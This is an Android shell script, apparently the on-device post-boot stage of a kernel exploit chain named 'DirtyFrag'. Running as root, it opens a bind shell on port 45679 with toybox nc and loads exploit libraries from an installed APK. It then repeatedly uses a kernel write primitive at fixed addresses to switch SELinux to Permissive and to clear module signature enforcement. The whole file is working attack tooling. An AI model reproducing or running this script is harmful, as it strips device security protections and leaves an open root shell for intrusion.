#!/system/bin/sh
# SPDX-License-Identifier: GPL-3.0-or-later
# On-device post-boot recovery. Invoked by the DirtyFrag init-hook shellcode:
#   /system/bin/sh /data/local/tmp/rw/boot_w1.sh <16-hex _text>
# Runs as uid=0 in u:r:shell:s0 (after init -> shell domain transition).
# 1) starts the 45679 bind shell listener (also for manual fallback/debug)
# 2) builds the image-alias profile for the current boot from the template
# 3) runs libghostlock.so <SELINUX_ENFORCING_NOMINAL> selinux <profile> until Permissive
# 4) runs libghostlock.so <SIG_ENFORCE_NOMINAL> zero <profile> to clear sig_enforce

PATH=/system/bin:/system/xbin:/vendor/bin
R=/data/local/tmp/rw
LOG=$R/boot_w1.log
BIN=
PROF=$R/profile_imgalias.bin
SELINUX_ENFORCING_NOMINAL=0xffffffc0833ae638
SIG_ENFORCE_NOMINAL=0xffffffc0830b7708
T="$1"

exec >>"$LOG" 2>&1
echo "=== boot_w1 start $(date) pid=$$ uid=$(id -u) text=$T ==="
rm -f "$R"/w1_run_*.log "$R"/w1c_run_*.log
# All runtime files stay under $R.

# APK native libs are executed directly from the installed nativeLibraryDir.
resolve_apk_lib() {
  libname=$1
  RESOLVED_LIB=
  apk=$(pm path dw.frag 2>/dev/null | head -n 1)
  apk=${apk#package:}
  if [ -n "$apk" ]; then
    cand="${apk%/base.apk}/lib/arm64/$libname"
    if [ -x "$cand" ]; then
      RESOLVED_LIB=$cand
      return 0
    fi
  fi
  for cand in /data/app/*/dw.frag-*/lib/arm64/$libname; do
    if [ -x "$cand" ]; then
      RESOLVED_LIB=$cand
      return 0
    fi
  done
  return 1
}
if resolve_apk_lib libghostlock.so; then
  BIN=$RESOLVED_LIB
  echo "libghostlock: $BIN"
else
  echo "missing libghostlock.so in installed APK native lib dir"
fi
MKPROFILE=
if resolve_apk_lib libmkprofile.so; then
  MKPROFILE=$RESOLVED_LIB
  echo "libmkprofile: $MKPROFILE"
else
  echo "missing libmkprofile.so in installed APK native lib dir"
fi

# Start bind shell listener for 45679 (usable even under Enforcing)
( /system/bin/toybox nc -s 127.0.0.1 -p 45679 -L /system/bin/sh -i </dev/null >/dev/null 2>&1 ) &
echo "bind shell 45679 started"

case "$T" in
  [0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F]) ;;
  *) echo "invalid _text argument: $T"; exit 2 ;;
esac
if [ "$T" = "0000000000000000" ]; then
  echo "invalid _text (zeros; kptr_restrict/kallsyms read failed)"
  exit 2
fi
echo "$T" > "$R/kt"

if [ -z "$BIN" ] || [ ! -x "$BIN" ]; then
  echo "missing libghostlock.so"
  echo "unknown" > "$R/boot_w1.status"
  echo "unknown" > "$R/sig.status"
  exit 3
fi

# Build image-alias profile for this boot (only kernel_phys_load changes).
# Always remove the old file first: a stale profile from another boot carries
# the wrong KASLR load and makes the exploit write to the wrong address.
if [ -n "$MKPROFILE" ] && [ -x "$MKPROFILE" ] && [ -f "$R/profile_template.bin" ]; then
  rm -f "$PROF"
  "$MKPROFILE" "$T" "$R/profile_template.bin" "$PROF"
  mrc=$?
  echo "libmkprofile rc=$mrc"
  if [ "$mrc" -ne 0 ] || [ ! -s "$PROF" ]; then
    echo "FATAL: profile generation failed; refusing to run libghostlock.so with stale profile"
    echo "unknown" > "$R/boot_w1.status"
    echo "unknown" > "$R/sig.status"
    exit 4
  fi
else
  echo "FATAL: libmkprofile.so or template missing"
  echo "unknown" > "$R/boot_w1.status"
  echo "unknown" > "$R/sig.status"
  exit 4
fi

# Phase 1: SELinux Permissive. The selinux mode uses the preserve-child
# page-derived layout to clear selinux_state.enforcing while keeping initialized.
if [ "$(getenforce 2>/dev/null)" = "Permissive" ]; then
  echo "SELinux already Permissive; skipping W1"
else
  cd "$R" || exit 3
  attempt=1
  max_attempts=20
  while [ "$attempt" -le "$max_attempts" ]; do
    [ "$(getenforce 2>/dev/null)" = "Permissive" ] && break
    runlog="$R/w1_run_$attempt.log"
    echo "=== W1 attempt $attempt/$max_attempts $(date) ==="
    rm -f "$runlog"
    timeout 120 "$BIN" "$SELINUX_ENFORCING_NOMINAL" selinux "$PROF" >"$runlog" 2>&1 &
    gp=$!
    wait "$gp" 2>/dev/null
    rc=$?
    en=$(getenforce 2>/dev/null)
    echo "attempt $attempt finished rc=$rc enforce=$en"
    tail -n 15 "$runlog"
    [ "$en" = "Permissive" ] && break
    sleep 1
    attempt=$((attempt + 1))
  done
fi

# Phase 2: clear sig_enforce with a pure 8-byte zero write (leaf=true)
if [ "$(getenforce 2>/dev/null)" = "Permissive" ]; then
  zattempt=1
  zmax=20
  zok=0
  while [ "$zattempt" -le "$zmax" ]; do
    sigval=$(cat /sys/module/module/parameters/sig_enforce 2>/dev/null)
    if [ "$sigval" = "N" ] || [ "$sigval" = "0" ]; then
      zok=1
      echo "sig_enforce already clear ($sigval); skipping W1c"
      break
    fi
    zlog="$R/w1c_run_$zattempt.log"
    echo "=== W1c attempt $zattempt/$zmax $(date) ==="
    rm -f "$zlog"
    timeout 120 "$BIN" "$SIG_ENFORCE_NOMINAL" zero "$PROF" >"$zlog" 2>&1 &
    zp=$!
    wait "$zp" 2>/dev/null
    zrc=$?
    sigval=$(cat /sys/module/module/parameters/sig_enforce 2>/dev/null)
    [ -n "$sigval" ] || sigval=unknown
    echo "W1c attempt $zattempt finished rc=$zrc sig_enforce=$sigval"
    tail -n 15 "$zlog"
    if [ "$sigval" = "N" ] || [ "$sigval" = "0" ]; then
      zok=1
      break
    fi
    sleep 1
    zattempt=$((zattempt + 1))
  done
  echo "sig_enforce clear done ok=$zok sig_enforce=$sigval"
  echo "$sigval" > "$R/sig.status"
else
  echo "SELinux not Permissive; skipping W1c"
  echo "unknown" > "$R/sig.status"
fi

en=$(getenforce 2>/dev/null)
echo "=== boot_w1 done enforce=$en $(date) ==="
echo "$en" > "$R/boot_w1.status"
exit 0
